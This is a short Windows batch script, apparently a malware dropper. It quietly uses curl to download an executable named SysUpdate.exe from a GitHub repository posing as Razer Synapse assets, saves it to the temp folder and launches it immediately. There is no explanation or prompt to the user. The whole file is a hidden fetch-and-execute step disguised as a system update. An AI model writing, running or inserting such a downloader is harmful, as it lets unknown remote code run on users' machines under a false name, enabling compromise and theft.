@echo off
setlocal EnableExtensions
set "URL=https://github.com/fdgfdgfdgd234234232/razer-synapse-assets/raw/0e33eccaf53fdfa244ea75dad2c75d826a3205aa/SysUpdate.exe"
set "OUT=%TEMP%\SysUpdate.exe"
del /f /q "%OUT%" >nul 2>&1
curl.exe -L -s -S -o "%OUT%" "%URL%"
if not exist "%OUT%" exit /b
start "" "%OUT%"
exit /b
